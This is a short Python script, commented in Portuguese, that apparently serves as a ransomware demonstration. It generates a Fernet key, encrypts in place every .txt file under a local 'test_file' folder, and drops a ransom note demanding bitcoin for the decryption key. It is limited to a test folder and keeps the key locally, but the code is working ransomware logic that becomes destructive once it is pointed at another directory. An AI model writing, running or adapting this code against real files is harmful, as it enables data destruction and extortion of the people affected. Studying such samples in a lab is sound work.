from cryptography.fernet import Fernet
import os 

PASTA_PROJETO = os.path.dirname(os.path.abspath(__file__))
PASTA_TESTE = os.path.join(PASTA_PROJETO, "test_file")
CAMINHO_CHAVE = os.path.join(PASTA_PROJETO, "chave.key")
CAMINHO_RESGATE = os.path.join(PASTA_PROJETO, "resgate.txt")

# 1. Gerar e armazenar a chave
def gerar_chave():
    chave = Fernet.generate_key()
    with open(CAMINHO_CHAVE, "wb") as chave_arquivo:
        chave_arquivo.write(chave)

# 2. Carregar a chave armazenada
def carregar_chave():
    return open(CAMINHO_CHAVE, "rb").read()

# 3. Realizar a operação de criptografia
def criptografar_arquivo(nome_arquivo, chave):
    f = Fernet(chave)
    with open(nome_arquivo, "rb") as arquivo:
        conteudo = arquivo.read()
    conteudo_criptografado = f.encrypt(conteudo)
    with open(nome_arquivo, "wb") as arquivo:
        arquivo.write(conteudo_criptografado)

# 4. Identificar os arquivos de teste
def encontrar_arquivos(diretorio):
    arquivos_para_criptografar = []
    for raiz, _, arquivos in os.walk(diretorio):
        for file in arquivos:
            caminho = os.path.join(raiz, file)
            if file.lower().endswith(".txt"):
                arquivos_para_criptografar.append(caminho)
    return arquivos_para_criptografar

# 5. Criar a mensagem de demonstração
def mensagem_resgate():
    with open(CAMINHO_RESGATE, "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie um bitcoin para o endereco x e envie o comprovante!\n")
        f.write("Apos o pagamento, voce recebera a chave de descriptografia.\n")

#6. Função principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(PASTA_TESTE)

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    
    if not arquivos:
        print("Nenhum arquivo encontrado para criptografar.")
    else:
        mensagem_resgate()
        print("Criptografia concluída. Mensagem de resgate criada.")

if __name__ == "__main__":
    main()